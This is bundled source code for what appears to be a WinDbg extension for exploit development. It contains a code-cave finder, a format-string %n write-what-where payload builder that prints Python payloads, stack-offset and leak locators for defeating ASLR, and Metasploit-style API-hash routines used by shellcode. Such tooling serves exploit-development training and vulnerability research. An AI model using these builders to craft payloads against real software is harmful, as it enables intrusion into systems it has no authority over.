            { key: "size", header: "Size", width: 11 },
            { key: "pattern", header: "Pattern", width: 7 },
            { key: "module", header: "Module", width: 16 },
            { key: "section", header: "Section", width: 8 },
            { key: "aslr", header: "ASLR" },
            { key: "prot", header: "Prot" },
            { key: "capability", header: "Capability", width: 14 }
          ];
          if (hasBadChars) {
            columns.push({ key: "addrSafe", header: "AddrSafe" });
            columns.push({ key: "safeVa", header: "SafeVA", width: pointerSize * 2 + 2 });
          }
          table(
            columns,
            caves.map((cave) => {
              const row = {
                va: formatAddress(cave.address, pointerSize),
                rva: formatAddress(BigInt(cave.rva), pointerSize),
                size: `0x${cave.size.toString(16).toUpperCase()} (${cave.size})`,
                pattern: cave.pattern,
                module: cave.module,
                section: cave.section,
                aslr: cave.aslr === "enabled" ? "yes" : cave.aslr === "disabled" ? "no" : "?",
                prot: protectionLabel(cave.readable, cave.writable, cave.executable),
                capability: displayCapabilities(cave.capabilities)
              };
              if (hasBadChars) {
                row.addrSafe = cave.addrSafe ? "yes" : "no";
                row.safeVa = cave.addrSafe ? "-" : cave.safeVa !== null ? formatAddress(cave.safeVa, pointerSize) : "(none)";
              }
              return row;
            })
          );
          if (hasBadChars) {
            const unsafeCount = caves.filter((c) => c.addrSafe === false).length;
            if (unsafeCount > 0) {
              const aslrNote = caves.some((c) => c.aslr === "enabled") ? " (ASLR addresses valid for current mapping only)" : "";
              info(`${unsafeCount} cave address(es) contain forbidden bytes${aslrNote}.`);
            }
          }
        }
        for (const warning of warnings) {
          warn(warning);
        }
        whyItMatters(
          "Code caves are unused regions within mapped images. Their suitability for execution, staging, or ROP workspaces depends on memory protection, address stability, and input constraints."
        );
        return {
          command: "code_caves",
          args: options,
          success: true,
          findings: caves.map((cave) => ({
            address: formatAddress(cave.address, pointerSize),
            rva: cave.rva,
            size: cave.size,
            pattern: cave.pattern,
            module: cave.module,
            modulePath: cave.modulePath,
            moduleBase: formatAddress(cave.moduleBase, pointerSize),
            section: cave.section,
            sectionExecutable: cave.sectionExecutable,
            aslr: cave.aslr,
            readable: cave.readable,
            writable: cave.writable,
            executable: cave.executable,
            capabilities: cave.capabilities,
            addrSafe: cave.addrSafe,
            badBytes: cave.badBytes.map((b) => formatHexByte(b)),
            safeOffset: cave.safeOffset,
            safeVa: cave.safeVa !== null ? formatAddress(cave.safeVa, pointerSize) : null
          })),
          warnings,
          errors: []
        };
      }
    };
  }

  // src/logic/fmtstr_logic.ts
  var WIDTHS = {
    byte: { bytes: 1, mask: 255, mod: 256, spec: "hhn" },
    word: { bytes: 2, mask: 65535, mod: 65536, spec: "hn" },
    dword: { bytes: 4, mask: 4294967295, mod: 4294967296, spec: "n" }
  };
  var PAD_WARN_THRESHOLD = 65536;
  function parseU32(value) {
    if (typeof value === "number" && Number.isFinite(value)) {
      return value >>> 0;
    }
    if (typeof value === "string") {
      const text = value.trim();
      if (/^0x[0-9a-fA-F]+$/.test(text)) {
        return Number.parseInt(text, 16) >>> 0;
      }
      if (/^[0-9a-fA-F]+$/.test(text) && /[a-fA-F]/.test(text)) {
        return Number.parseInt(text, 16) >>> 0;
      }
      if (/^[0-9]+$/.test(text)) {
        return Number.parseInt(text, 10) >>> 0;
      }
    }
    throw new Error(`Cannot parse "${String(value)}" as a 32-bit value.`);
  }
  function dwordLE2(value) {
    return [value & 255, value >>> 8 & 255, value >>> 16 & 255, value >>> 24 & 255];
  }
  function buildFormatString(options) {
    var _a, _b, _c;
    const width = (_a = options.width) != null ? _a : "word";
    const spec = WIDTHS[width];
    const prefix = (_b = options.prefix) != null ? _b : 0;
    const exclude = new Set(((_c = options.exclude) != null ? _c : []).map((b) => b & 255));
    const warnings = [];
    if (!Number.isInteger(options.argIndex) || options.argIndex < 1) {
      throw new Error("argIndex must be a positive integer (the positional %N$ index of the first buffer dword).");
    }
    if (options.writes.length === 0) {
      throw new Error("writes must contain at least one { addr, value } pair.");
    }
    const chunksPerWrite = 4 / spec.bytes;
    const entries = [];
    for (const write2 of options.writes) {
      const addr = write2.addr >>> 0;
      const value = write2.value >>> 0;
      for (let c = 0; c < chunksPerWrite; c += 1) {
        const shift = c * spec.bytes * 8;
        const chunkVal = width === "dword" ? value >>> 0 : value >>> shift & spec.mask;
        entries.push({ targetAddr: addr + c * spec.bytes >>> 0, chunkVal });
      }
    }
    entries.sort((a, b) => a.chunkVal - b.chunkVal);
    const addressDwords = entries.map((entry) => entry.targetAddr);
    const addressBlock = addressDwords.flatMap(dwordLE2);
    const addressBlockLen = addressBlock.length;
    let runningCount = prefix + addressBlockLen >>> 0;
    const rows = [];
    let formatString = "";
    entries.forEach((entry, i) => {
      const arg = options.argIndex + i;
      const current = runningCount % spec.mod;
      const pad3 = (entry.chunkVal - current + spec.mod) % spec.mod;
      if (pad3 > PAD_WARN_THRESHOLD) {
        warnings.push(
          `Chunk ${i} needs ${pad3} padding bytes (target 0x${entry.chunkVal.toString(16)}). Consider a narrower width to shrink the payload.`
        );
      }
      const fragment = (pad3 > 0 ? `%${pad3}c` : "") + `%${arg}$${spec.spec}`;
      formatString += fragment;
      runningCount += pad3;
      const written = runningCount % spec.mod;
      if (written !== entry.chunkVal) {
        throw new Error(`Internal error: chunk ${i} would write 0x${written.toString(16)}, expected 0x${entry.chunkVal.toString(16)}.`);
      }
      rows.push({
        chunk: i,
        targetAddr: entry.targetAddr,
        value: entry.chunkVal,
        arg,
        cumCount: runningCount,
        specifier: fragment
      });
    });
    for (const write2 of options.writes) {
      for (const b of dwordLE2(write2.addr >>> 0)) {
        if (exclude.has(b)) {
          warnings.push(`Target address 0x${(write2.addr >>> 0).toString(16).toUpperCase().padStart(8, "0")} contains badchar 0x${b.toString(16).padStart(2, "0")} \u2014 cannot be delivered as-is.`);
          break;
        }
      }
    }
    const formatBytes = [...formatString].map((ch) => ch.charCodeAt(0));
    for (const b of formatBytes) {
      if (exclude.has(b)) {
        warnings.push(`Format string contains badchar 0x${b.toString(16).padStart(2, "0")} (character "${String.fromCharCode(b)}").`);
        break;
      }
    }
    return {
      addressBlock,
      addressDwords,
      formatString,
      payload: [...addressBlock, ...formatBytes],
      rows,
      warnings
    };
  }

  // src/commands/fmtstr.ts
  function hexByte2(value) {
    return value.toString(16).toUpperCase().padStart(2, "0");
  }
  function toPythonBytes(bytes) {
    return `b"${bytes.map((b) => `\\x${b.toString(16).padStart(2, "0")}`).join("")}"`;
  }
  function isPrintableAscii(bytes) {
    return bytes.every((b) => b >= 32 && b <= 126);
  }
  function parseWrites(raw) {
    if (!Array.isArray(raw)) {
      if (raw && typeof raw === "object") {
        return parseWrites([raw]);
      }
      throw new Error("writes must be an array of { addr, value } pairs.");
    }
    return raw.map((entry, i) => {
      if (!entry || typeof entry !== "object") {
        throw new Error(`writes[${i}] must be an object with addr and value.`);
      }
      const record = entry;
      if (record.addr === void 0 || record.value === void 0) {
        throw new Error(`writes[${i}] requires both addr and value.`);
      }
      return { addr: parseU32(record.addr), value: parseU32(record.value) };
    });
  }
  function normalizeWidth(value) {
    if (value === "byte" || value === "word" || value === "dword") {
      return value;
    }
    return "word";
  }
  function createFmtBuildCommand() {
    return {
      name: "fmt_build",
      description: "Build a format-string %n write-what-where payload.",
      usage: "dx @$osed().fmt.build(addr, value, argIndex, width?, exclude?, prefix?)",
      examples: [
        "dx @$osed().fmt.build(0x00402118, 0x625011AF, 6)",
        'dx @$osed().fmt.build(0x00402118, 0x625011AF, 6, "word", "00 0A 0D")'
      ],
      schema: {
        writes: { type: ["array", "object"], required: true },
        argIndex: { type: "number", min: 1, required: true },
        width: { type: "string", enum: ["byte", "word", "dword"], default: "word" },
        exclude: { type: "array", elementType: "number", default: [0, 10, 13] },
        prefix: { type: "number", min: 0, default: 0 }
      },
      execute(options) {
        var _a, _b;
        const writes2 = parseWrites(options.writes);
        const argIndex = options.argIndex;
        const width = normalizeWidth(options.width);
        const normalizedExclude = normalizeByteArray((_a = options.exclude) != null ? _a : [0, 10, 13]);
        const prefix = (_b = options.prefix) != null ? _b : 0;
        const result3 = buildFormatString({
          writes: writes2,
          argIndex,
          width,
          exclude: normalizedExclude.values,
          prefix
        });
        const warnings = [...result3.warnings];
        if (normalizedExclude.warning) {
          warnings.push(normalizedExclude.warning);
        }
        section("Format String Builder");
        info(`Writes:   ${writes2.length} (${width}-granularity, ${result3.rows.length} chunks)`);
        info(`ArgIndex: ${argIndex}  Prefix: ${prefix}`);
        section("Chunk breakdown");
        table(
          [
            { key: "chunk", header: "Chunk", width: 6 },
            { key: "addr", header: "TargetAddr", width: 12 },
            { key: "value", header: "Value", width: 8 },
            { key: "arg", header: "Arg", width: 5 },
            { key: "count", header: "CumCount", width: 10 },
            { key: "spec", header: "Specifier", width: 18 }
          ],
          result3.rows.map((row) => ({
            chunk: `${row.chunk}`,
            addr: `0x${row.targetAddr.toString(16).toUpperCase().padStart(8, "0")}`,
            value: `0x${row.value.toString(16).toUpperCase()}`,
            arg: `${row.arg}`,
            count: `${row.cumCount}`,
            spec: row.specifier
          }))
        );
        section("Address block");
        for (let i = 0; i < result3.addressDwords.length; i += 1) {
          const dword = result3.addressDwords[i];
          const bytes = result3.addressBlock.slice(i * 4, i * 4 + 4).map(hexByte2).join(" ");
          print(`  ${bytes}    ; slot ${i} -> %${argIndex + i}$  (0x${dword.toString(16).toUpperCase().padStart(8, "0")})`);
        }
        section("Format string");
        print(result3.formatString);
        section("Python");
        print("def p32(v): return struct.pack('<I', v)");
        print("payload = (");
        for (const dword of result3.addressDwords) {
          print(`    p32(0x${dword.toString(16).toUpperCase().padStart(8, "0")}) +`);
        }
        const fmtBytes = [...result3.formatString].map((ch) => ch.charCodeAt(0));
        const fmtLiteral = isPrintableAscii(fmtBytes) ? `b"${result3.formatString.replace(/"/g, '\\"')}"` : toPythonBytes(fmtBytes);
        print(`    ${fmtLiteral}`);
        print(")");
        section("Payload (hex)");
        print(result3.payload.map(hexByte2).join(" "));
        if (warnings.length > 0) {
          section("Warnings");
          for (const warning of warnings) {
            warn(warning);
          }
        }
        whyItMatters("Format-string %n writes are pure arithmetic on the printed-byte count \u2014 automating it removes the most error-prone hand calculation in the module.");
        return {
          command: "fmt_build",
          args: options,
          success: true,
          findings: [
            {
              width,
              argIndex,
              prefix,
              addressDwords: result3.addressDwords,
              formatString: result3.formatString,
              payload: result3.payload,
              rows: result3.rows
            }
          ],
          warnings,
          errors: []
        };
      }
    };
  }
  function readStackPointer(pointerSize) {
    var _a, _b;
    const thread = host.currentThread;
    const regsRoot = (_a = thread == null ? void 0 : thread.Registers) != null ? _a : void 0;
    const userRegs = (_b = regsRoot == null ? void 0 : regsRoot.User) != null ? _b : regsRoot;
    if (!userRegs) {
      return void 0;
    }
    const name = pointerSize === 8 ? "rsp" : "esp";
    for (const key2 of Object.keys(userRegs)) {
      if (key2.toLowerCase() === name || key2.toLowerCase() === (pointerSize === 8 ? "esp" : "rsp")) {
        try {
          const value = userRegs[key2];
          if (typeof value === "bigint") return value;
          if (typeof value === "number") return BigInt(value);
          const parsed = BigInt(String(value));
          return parsed;
        } catch (_error) {
          return void 0;
        }
      }
    }
    return void 0;
  }
  function stackBounds(pointerSize) {
    var _a;
    if (pointerSize !== 4) {
      return {};
    }
    const thread = host.currentThread;
    let teb;
    const raw = (_a = thread == null ? void 0 : thread.Teb) != null ? _a : thread == null ? void 0 : thread.TebAddress;
    try {
      if (typeof raw === "bigint") teb = raw;
      else if (typeof raw === "number") teb = BigInt(raw);
      else if (raw !== void 0) teb = BigInt(String(raw));
    } catch (_error) {
      teb = void 0;
    }
    if (teb === void 0) {
      return {};
    }
    try {
      const base = readPointer(teb + BigInt(4), 4);
      const limit = readPointer(teb + BigInt(8), 4);
      return { base, limit };
    } catch (_error) {
      return {};
    }
  }
  function classify(value, marker, bounds, sp) {
    if ((value & BigInt(4294967295)) === BigInt(marker >>> 0)) {
      return "marker";
    }
    const module = findModuleByAddress(value);
    if (module) {
      return `ptr->${module.name}`;
    }
    if (bounds.base !== void 0 && bounds.limit !== void 0 && value >= bounds.limit && value < bounds.base) {
      return "ptr->stack";
    }
    if (bounds.base === void 0 && sp !== void 0) {
      const delta = value > sp ? value - sp : sp - value;
      if (delta < BigInt(1048576)) {
        return "ptr->stack";
      }
    }
    if (tryReadMemory(value, 4)) {
      return "ptr->readable";
    }
    return "";
  }
  function analyzeFormatString(text) {
    const findings = [];
    const expression = /%(?:\d+\$)?[-+ #0']*(?:\*|\d+)?(?:\.(?:\*|\d+)?)?(?:hh|h|ll|l|j|z|t|L)?([%cCdiouxXfFeEgGaAnpsS])/g;
    for (const match of text.matchAll(expression)) {
      const conversion = match[1].toLowerCase();
      if (conversion === "%") continue;
      findings.push({
        token: match[0],
        conversion,
        disclosure: conversion === "p" || conversion === "s" || conversion === "n",
        write: conversion === "n"
      });
    }
    return findings;
  }
  function readAsciiString(address, max) {
    const bytes = [];
    for (let offset = 0; offset < max; offset += 1) {
      const next = tryReadMemory(address + BigInt(offset), 1);
      if (!next) return void 0;
      if (next[0] === 0) return { text: String.fromCharCode(...bytes), terminated: true };
      bytes.push(next[0]);
    }
    return { text: String.fromCharCode(...bytes), terminated: false };
  }
  var FORMAT_ARGUMENT_OFFSETS = {
    printf: 4,
    fprintf: 8,
    sprintf: 8,
    snprintf: 12
  };
  function createFmtInspectCommand() {
    return {
      name: "fmt_inspect",
      description: "Inspect a paused x86 printf-family call and classify its format argument.",
      usage: "dx @$osed().fmt.inspect(family?, formatArgOffset?, max?)",
      examples: [
        'dx @$osed().fmt.inspect("printf")',
        'dx @$osed().fmt.inspect("snprintf")',
        'dx @$osed().fmt.inspect("printf", 4, 512)'
      ],
      schema: {
        family: { type: "string", enum: ["printf", "fprintf", "sprintf", "snprintf"], default: "printf" },
        formatArgOffset: { type: "number", min: 0 },
        max: { type: "number", min: 1, max: 4096, default: 512 }
      },
      execute(options) {
        var _a;
        const pointerSize = getPointerSize();
        if (pointerSize !== 4) {
          return {
            command: "fmt_inspect",
            args: options,
            success: false,
            findings: [],
            warnings: [],
            errors: ["fmt.inspect currently supports x86 cdecl printf-family calls only; x64 ABI argument decoding is not implemented."]
          };
        }
        const sp = readStackPointer(pointerSize);
        if (sp === void 0) {
          return { command: "fmt_inspect", args: options, success: false, findings: [], warnings: [], errors: ["ESP is unavailable \u2014 break at a supported printf-family call entry or call site."] };
        }
        const family = options.family;
        const formatArgOffset = (_a = options.formatArgOffset) != null ? _a : FORMAT_ARGUMENT_OFFSETS[family];
        const pointerBytes = tryReadMemory(sp + BigInt(formatArgOffset), 4);
        if (!pointerBytes) {
          return {
            command: "fmt_inspect",
            args: options,
            success: false,
            findings: [],
            warnings: [],
            errors: [`Could not read ${family} format argument at ESP+0x${formatArgOffset.toString(16)} (ESP=${formatAddress(sp, pointerSize)}). Break at the ${family} entry/call site, or supply the observed format-argument offset explicitly.`]
          };
        }
        const formatAddress2 = BigInt(pointerBytes[0] | pointerBytes[1] << 8 | pointerBytes[2] << 16 | pointerBytes[3] << 24) & BigInt(4294967295);
        const string = readAsciiString(formatAddress2, options.max);
        if (!string) {
          const likelyPattern = formatAddress2 === BigInt(2425393296) ? " The value is a NOP-pattern dword, which strongly suggests this is not a live format-call frame." : "";
          return {
            command: "fmt_inspect",
            args: options,
            success: false,
            findings: [],
            warnings: [],
            errors: [`Could not read ${family} format string at ${formatAddress(formatAddress2, pointerSize)} from [ESP+0x${formatArgOffset.toString(16)}] (ESP=${formatAddress(sp, pointerSize)}).${likelyPattern} Break at ${family} entry or immediately before its call instruction; at a different call site, pass the correct formatArgOffset.`]
          };
        }
        const specifiers = analyzeFormatString(string.text);
        const writes2 = specifiers.filter((specifier) => specifier.write);
        const disclosures = specifiers.filter((specifier) => specifier.disclosure);
        let markerIndex;
        for (let index = 0; index < 40; index += 1) {
          const cell = tryReadMemory(sp + BigInt(formatArgOffset + 4 + index * 4), 4);
          if (!cell) break;
          const value = (cell[0] | cell[1] << 8 | cell[2] << 16 | cell[3] << 24) >>> 0;
          if (value === 1094795585) {
            markerIndex = index + 1;
            break;
          }
        }
        const warnings = [];
        if (!string.terminated) warnings.push(`Format string was truncated at ${options.max} bytes without a terminator.`);
        section("FORMAT CALL INSPECTION");
        info(`Family: ${family} | ABI: x86 cdecl | ESP: ${formatAddress(sp, pointerSize)}`);
        print(`Format argument: ESP+0x${formatArgOffset.toString(16).toUpperCase()} -> ${formatAddress(formatAddress2, pointerSize)}`);
        print(`Format text: ${JSON.stringify(string.text)}`);
        table(
          [{ key: "token", header: "Specifier", width: 16 }, { key: "meaning", header: "Classification", width: 30 }],
          specifiers.map((specifier) => ({ token: specifier.token, meaning: specifier.write ? "potential %n memory-write primitive" : specifier.disclosure ? "potential disclosure primitive" : "format conversion" }))
        );
        section("ASSESSMENT");
        print(`  Controlled marker in scanned varargs: ${markerIndex === void 0 ? "not observed" : `%${markerIndex}$`}`);
        print(`  Potential disclosure specifiers: ${disclosures.length}`);
        print(`  Potential write specifiers (%n): ${writes2.length}`);
        print("  Reachability, attacker control, and externally observable output are not established.");
        return {
          command: "fmt_inspect",
          args: options,
          success: true,
          findings: [{ family, esp: sp, formatArgOffset, formatAddress: formatAddress2, format: string.text, terminated: string.terminated, specifiers, markerIndex }],
          warnings,
          errors: []
        };
      }
    };
  }
  function createFmtOffsetCommand() {
    return {
      name: "fmt_offset",
      description: "Locate the controlled parameter index and leakable pointers on the stack at a printf-family call.",
      usage: "dx @$osed().fmt.offset(0x41414141, 40, 8)",
      examples: [
        "dx @$osed().fmt.offset()",
        "dx @$osed().fmt.offset(0x41414141, 40)",
        "dx @$osed().fmt.offset(0x41414141, 40, 8)"
      ],
      schema: {
        marker: { type: "number", default: 1094795585 },
        count: { type: "number", min: 1, max: 256, default: 40 },
        firstArg: { type: "number", min: 0, default: 8 }
      },
      execute(options) {
        var _a, _b, _c;
        const pointerSize = getPointerSize();
        const marker = ((_a = options.marker) != null ? _a : 1094795585) >>> 0;
        const count = (_b = options.count) != null ? _b : 40;
        const firstArg = (_c = options.firstArg) != null ? _c : 8;
        const warnings = [];
        if (pointerSize !== 4) {
          warnings.push("fmt.offset parameter mapping is calibrated for x86 (cdecl) printf-family calls.");
        }
        const sp = readStackPointer(pointerSize);
        if (sp === void 0) {
          return {
            command: "fmt_offset",
            args: options,
            success: false,
            findings: [],
            warnings,
            errors: ["Stack pointer unavailable \u2014 is the target broken in?"]
          };
        }
        const bounds = stackBounds(pointerSize);
        const base = sp + BigInt(firstArg);
        const rows = [];
        let markerIndex;
        for (let i = 0; i < count; i += 1) {
          const stackAddr = base + BigInt(i * 4);
          const cell = tryReadMemory(stackAddr, 4);
          if (!cell) {
            warnings.push(`Stack read failed at ${formatAddress(stackAddr, pointerSize)}; stopping scan.`);
            break;
          }
          const value = BigInt(cell[0] | cell[1] << 8 | cell[2] << 16 | cell[3] << 24) & BigInt(4294967295);
          const meaning = classify(value, marker, bounds, sp);
          const idx = i + 1;
          if (meaning === "marker" && markerIndex === void 0) {
            markerIndex = idx;
          }
          rows.push({ idx, stackAddr, value, meaning });
        }
        section("Format String Parameter Map");
        info(`${pointerSize === 8 ? "RSP" : "ESP"}: ${formatAddress(sp, pointerSize)}  firstArg: +${firstArg}  marker: 0x${marker.toString(16).toUpperCase().padStart(8, "0")}`);
        info(markerIndex !== void 0 ? `Controlled parameter index: %${markerIndex}$  (use argIndex ${markerIndex} in fmt.build)` : "Marker not found in scanned range \u2014 adjust firstArg/count or check the buffer.");
        table(
          [
            { key: "idx", header: "Idx", width: 5 },
            { key: "stackAddr", header: "StackAddr", width: 12 },
            { key: "value", header: "Value", width: 12 },
            { key: "meaning", header: "Meaning", width: 18 }
          ],
          rows.map((row) => ({
            idx: `%${row.idx}$`,
            stackAddr: formatAddress(row.stackAddr, pointerSize),
            value: `0x${row.value.toString(16).toUpperCase().padStart(8, "0")}`,
            meaning: row.meaning || "-"
          }))
        );
        whyItMatters("Format-string exploitation hinges on knowing which parameter index reaches your buffer and which stack slots leak module/stack pointers for ASLR defeat.");
        return {
          command: "fmt_offset",
          args: options,
          success: true,
          findings: [{ markerIndex, esp: sp, firstArg, marker, slots: rows }],
          warnings,
          errors: []
        };
      }
    };
  }
  function createFmtCommands() {
    return [createFmtBuildCommand(), createFmtOffsetCommand(), createFmtInspectCommand()];
  }

  // src/core/dx_result.ts
  var DxRow = class {
    constructor(values) {
      for (const [key2, value] of Object.entries(values)) {
        this[key2] = value;
      }
    }
    toString() {
      const pairs = Object.entries(this).filter(([, value]) => typeof value === "string");
      return pairs.map(([key2, value]) => `${key2}: ${stripDml(value)}`).join(" | ");
    }
  };
  var DxRows = class {
    constructor(title, values) {
      Object.defineProperty(this, "title", {
        value: title,
        enumerable: false,
        configurable: false,
        writable: false
      });
      Object.defineProperty(this, "values", {
        value: values,
        enumerable: false,
        configurable: false,
        writable: false
      });
      this.length = values.length;
      values.forEach((row, index) => {
        Object.defineProperty(this, index, {
          value: row,
          enumerable: false,
          configurable: false,
          writable: false
        });
      });
    }
    [Symbol.iterator]() {
      return this.values[Symbol.iterator]();
    }
    map(callback) {
      return this.values.map(callback);
    }
    forEach(callback) {
      this.values.forEach(callback);
    }
    slice(start, end) {
      return this.values.slice(start, end);
    }
    toArray() {
      return [...this.values];
    }
    toString() {
      return `${this.title}: ${this.length} row${this.length === 1 ? "" : "s"}; expand rows[N] for details`;
    }
  };
  var DxResult = class {
    constructor(title, rows) {
      this.title = title;
      this.rows = new DxRows(title, rows.map((row) => new DxRow(row)));
      this.length = this.rows.length;
    }
    toString() {
      return `${this.title}: ${this.length} row${this.length === 1 ? "" : "s"}`;
    }
  };
  function toDxResult(title, rows) {
    return new DxResult(title, rows);
  }

  // src/shellcode/index.ts
  var MetasploitRor13Provider = class {
    constructor() {
      this.algorithm = "metasploit_ror13";
      this.aliases = ["ror13", "msf_ror13"];
      this.description = "Classic Metasploit-style API hash: ROR 13 then add byte.";
    }
    ror32(value, bits) {
      const shift = bits & 31;
      return (value >>> shift | value << 32 - shift) >>> 0;
    }
    hash(text) {
      let hash = 0;
      for (const byte of asciiBytes(text)) {
        hash = this.ror32(hash, 13);
        hash = hash + byte >>> 0;
      }
      return hash >>> 0;
    }
  };
  var HashResolver = class {
    constructor(providers) {
      this.defaultAlias = "ror13";
      var _a;
      const configured = providers != null ? providers : [
        new MetasploitRor13Provider(),
        new Crc32Provider(),
        new Rol7AddProvider()
      ];
      this.canonicalProviders = configured;
      this.providers = /* @__PURE__ */ new Map();
      for (const provider of configured) {
        this.providers.set(provider.algorithm.toLowerCase(), provider);
        for (const alias of (_a = provider.aliases) != null ? _a : []) {
          this.providers.set(alias.toLowerCase(), provider);
        }
      }
    }
    compute(exportsList, algorithm) {
      const provider = this.resolveProvider(algorithm);
      if (!provider) {
        throw new Error(`Unknown hash algorithm "${algorithm}". Supported: ${this.supportedAlgorithms().join(", ")}.`);
      }
      const label = this.displayName(provider);
      return exportsList.filter((entry) => entry.name.length > 0).map((entry) => ({
        Algorithm: label,
        Hash: `0x${provider.hash(entry.name).toString(16).toUpperCase().padStart(8, "0")}`,
        Name: entry.name,
        Address: toDmlAddress(entry.va, "u")
      })).sort((a, b) => a.Name.localeCompare(b.Name));
    }
    hashValue(text, algorithm) {
      const provider = this.resolveProvider(algorithm);
      if (!provider) {
        throw new Error(`Unknown hash algorithm "${algorithm}". Supported: ${this.supportedAlgorithms().join(", ")}.`);
      }
      return {
        Input: text,
        Algorithm: this.displayName(provider),
        Hash: `0x${provider.hash(text).toString(16).toUpperCase().padStart(8, "0")}`
      };
    }
    listAlgorithms() {
      const defaultProvider = this.resolveProvider(this.defaultAlias);
      return this.canonicalProviders.map((provider) => {
        var _a;
        return {
          Algorithm: provider.algorithm,
          Aliases: ((_a = provider.aliases) != null ? _a : []).join(", "),
          Description: provider.description,
          Default: provider === defaultProvider ? "yes" : "no"
        };
      }).sort((a, b) => a.Algorithm.localeCompare(b.Algorithm));
    }
    supportedAlgorithms() {
      return Array.from(this.providers.keys()).sort();
    }
    resolveProvider(algorithm) {
      const selected = (algorithm != null ? algorithm : this.defaultAlias).trim().toLowerCase();
      return this.providers.get(selected);
    }
    displayName(provider) {
      return provider.aliases && provider.aliases.length > 0 ? provider.aliases[0].toUpperCase() : provider.algorithm;
    }
  };
  var Crc32Provider = class {
    constructor() {
      this.algorithm = "crc32";
      this.description = "CRC32 (IEEE polynomial 0xEDB88320) over ASCII bytes.";
      this.table = this.buildTable();
    }
    hash(text) {
      let crc = 4294967295;
      for (const byte of asciiBytes(text)) {
        const index = (crc ^ byte) & 255;
        crc = crc >>> 8 ^ this.table[index];
      }
      return (crc ^ 4294967295) >>> 0;
    }
    buildTable() {
      const table2 = [];
      for (let i = 0; i < 256; i += 1) {
        let value = i;
        for (let bit = 0; bit < 8; bit += 1) {
          if ((value & 1) === 1) {
            value = value >>> 1 ^ 3988292384;
          } else {
            value >>>= 1;
          }
        }
        table2.push(value >>> 0);
      }
      return table2;
    }
  };
  var Rol7AddProvider = class {
    constructor() {
      this.algorithm = "rol7_add";
      this.aliases = ["rol7"];
      this.description = "Rotate-left by 7 then add byte (32-bit accumulator).";
    }
    rol32(value, bits) {
      const shift = bits & 31;
      return (value << shift | value >>> 32 - shift) >>> 0;
    }
    hash(text) {
      let hash = 0;
      for (const byte of asciiBytes(text)) {
        hash = this.rol32(hash, 7);
        hash = hash + byte >>> 0;
      }
      return hash >>> 0;
    }
  };
  function asciiBytes(text) {
    const bytes = [];
    for (let i = 0; i < text.length; i += 1) {
      const code = text.charCodeAt(i);
      if (code > 127) {
        throw new Error("Hash input must be ASCII for shellforge parity.");
      }
      bytes.push(code & 255);
    }
    return bytes;
  }
  var PEParser = class {
    constructor(pointerSize) {
      this.pointerSize = pointerSize;
    }
    parseHeaders(module) {
      const base = module.base;
      const mz = readUint16LE(base);
      if (mz !== 23117) {
        throw new Error(`Invalid DOS header for ${module.name}.`);
      }
      const eLfanew = readUint32LE(base + BigInt(60));
      const ntHeader = base + BigInt(eLfanew);
      const signature = readUint32LE(ntHeader);
      if (signature !== 17744) {
        throw new Error(`Invalid NT header signature for ${module.name}.`);
      }
      const machine = readUint16LE(ntHeader + BigInt(4));
      let timeDateStamp = 0;
      try {
        timeDateStamp = readUint32LE(ntHeader + BigInt(8));
      } catch (_error) {
      }
      const optionalHeader = ntHeader + BigInt(24);
      const optionalHeaderMagic = readUint16LE(optionalHeader);
      const isPe32Plus = optionalHeaderMagic === 523;
      if (!isPe32Plus && optionalHeaderMagic !== 267) {
        throw new Error(`Unsupported optional header magic 0x${optionalHeaderMagic.toString(16)}.`);
      }
      const entryPointRva = readUint32LE(optionalHeader + BigInt(16));
      const imageBase = isPe32Plus ? readPointer(optionalHeader + BigInt(24), 8) : BigInt(readUint32LE(optionalHeader + BigInt(28)));
      const sizeOfImage = readUint32LE(optionalHeader + BigInt(56));
      const dataDirectoryOffset = optionalHeader + BigInt(isPe32Plus ? 112 : 96);
      const exportDirectoryRva = readUint32LE(dataDirectoryOffset);
      const exportDirectorySize = readUint32LE(dataDirectoryOffset + BigInt(4));
      return {
        dosHeader: base,
        eLfanew,
        ntHeader,
        machine,
        machineName: machineToString(machine),
        timeDateStamp,
        entryPointRva,
        entryPointVa: base + BigInt(entryPointRva),
        imageBase,
        sizeOfImage,
        optionalHeaderMagic,
        exportDirectoryRva,
        exportDirectoryVa: base + BigInt(exportDirectoryRva),
        exportDirectorySize
      };
    }
    parseExports(module) {
      var _a;
      const exportInfo = this.parseExportDirectory(module);
      if (!exportInfo) {
        return [];
      }
      if (exportInfo.numberOfFunctions === 0 || exportInfo.addressOfFunctionsRva === 0) {
        return [];
      }
      const functionsVa = module.base + BigInt(exportInfo.addressOfFunctionsRva);
      const namesVa = module.base + BigInt(exportInfo.addressOfNamesRva);
      const ordinalsVa = module.base + BigInt(exportInfo.addressOfNameOrdinalsRva);
      const namesByIndex = /* @__PURE__ */ new Map();
      for (let i = 0; i < exportInfo.numberOfNames; i += 1) {
        const nameRva = readUint32LE(namesVa + BigInt(i * 4));
        const ordinalIndex = readUint16LE(ordinalsVa + BigInt(i * 2));
        const nameAddress = module.base + BigInt(nameRva);
        namesByIndex.set(ordinalIndex, readAsciiString2(nameAddress, 512));
      }
      const entries = [];
      for (let index = 0; index < exportInfo.numberOfFunctions; index += 1) {
        const rva = readUint32LE(functionsVa + BigInt(index * 4));
        const va = module.base + BigInt(rva);
        const ordinal = exportInfo.ordinalBase + index;
        entries.push({
          ordinal,
          rva,
          va,
          name: (_a = namesByIndex.get(index)) != null ? _a : ""
        });
      }
      return entries;
    }
    formatHeaderRows(module) {
      const headers = this.parseHeaders(module);
      return [
        { Field: "Base", Value: toDmlAddress(module.base, "db") },
        { Field: "DOS Header", Value: toDmlAddress(headers.dosHeader, "db") },
        { Field: "e_lfanew", Value: `0x${headers.eLfanew.toString(16).toUpperCase()}` },
        { Field: "NT Header", Value: toDmlAddress(headers.ntHeader, "db") },
        { Field: "Machine", Value: `${headers.machineName} (0x${headers.machine.toString(16).toUpperCase()})` },
        { Field: "EntryPoint", Value: `${toDmlAddress(headers.entryPointVa, "u")} (RVA 0x${headers.entryPointRva.toString(16).toUpperCase()})` },
        { Field: "ImageBase", Value: formatAddress(headers.imageBase, this.pointerSize) },
        { Field: "SizeOfImage", Value: `0x${headers.sizeOfImage.toString(16).toUpperCase()}` },
        { Field: "ExportDir RVA", Value: `0x${headers.exportDirectoryRva.toString(16).toUpperCase()}` },
        { Field: "ExportDir VA", Value: toDmlAddress(headers.exportDirectoryVa, "db") }
      ];
    }
    parseExportDirectory(module) {
      const headers = this.parseHeaders(module);
      if (headers.exportDirectoryRva === 0 || headers.exportDirectorySize === 0) {
        return void 0;
      }
      const exportDir = module.base + BigInt(headers.exportDirectoryRva);
